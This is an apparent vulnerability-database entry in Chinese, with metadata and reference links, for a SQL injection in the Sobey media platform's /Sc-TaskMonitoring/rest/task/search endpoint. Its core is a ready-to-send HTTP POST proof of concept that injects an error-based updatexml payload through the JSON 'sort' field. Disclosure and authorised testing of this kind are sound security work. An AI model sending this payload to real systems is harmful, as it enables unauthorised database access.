---
title: 索贝融媒体 /Sc-TaskMonitoring/rest/task/search SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 索贝
product: 索贝
published: '2024-11-20'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/bb13751c-1cc8-433e-b709-7b7cd1e59f56
biupoc_url: https://poc.biu.life/ti/iXgLtQM25DkJ0x2DEOThZIYytA8DqSSkgSC-FFtAkahQhmsn52RaBDbqWWyQziScjoI5uxgT0pfw52W3B7wBLWNHOk5TIqkRrnwEclLX2boq5Mqhn2RSLgiRGa5bbw
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%88%90%E9%83%BD%E7%B4%A2%E8%B4%9D%E6%95%B0%E7%A0%81%E7%A7%91%E6%8A%80/%E7%B4%A2%E8%B4%9D%E8%9E%8D%E5%AA%92%E4%BD%93search%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1859196223271780353
- https://cn-sec.com/archives/3425082.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%88%90%E9%83%BD%E7%B4%A2%E8%B4%9D%E6%95%B0%E7%A0%81%E7%A7%91%E6%8A%80/%E7%B4%A2%E8%B4%9D%E8%9E%8D%E5%AA%92%E4%BD%93restore%20%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-8478.html
---

# 索贝融媒体 /Sc-TaskMonitoring/rest/task/search SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iXgLtQM25DkJ0x2DEOThZIYytA8DqSSkgSC-FFtAkahQhmsn52RaBDbqWWyQziScjoI5uxgT0pfw52W3B7wBLWNHOk5TIqkRrnwEclLX2boq5Mqhn2RSLgiRGa5bbw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：索贝
- **收录日期**：2024-11-20
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /Sc-TaskMonitoring/rest/task/search HTTP/1.1
Host:
Content-Type: application/json;charset=UTF-8
Cookie: token=5ab95532238da1b7d9eb20de7ecef90e; siteCode=S1
 
{"page":1,"search":{"assignedCodes":""},"size":10,"date":{},"sort":{"field":"1 and(updatexml(1,concat(0x7e,(select md5(123456))),1))","desc":true}}
```

独立文件：[`pocs/2024/2024_索贝融媒体-sc-taskmonitoring-rest-task-search-sql注入漏洞.http`](../../pocs/2024/2024_索贝融媒体-sc-taskmonitoring-rest-task-search-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/bb13751c-1cc8-433e-b709-7b7cd1e59f56
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%88%90%E9%83%BD%E7%B4%A2%E8%B4%9D%E6%95%B0%E7%A0%81%E7%A7%91%E6%8A%80/%E7%B4%A2%E8%B4%9D%E8%9E%8D%E5%AA%92%E4%BD%93search%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1859196223271780353
- https://cn-sec.com/archives/3425082.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%88%90%E9%83%BD%E7%B4%A2%E8%B4%9D%E6%95%B0%E7%A0%81%E7%A7%91%E6%8A%80/%E7%B4%A2%E8%B4%9D%E8%9E%8D%E5%AA%92%E4%BD%93restore%20%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-8478.html
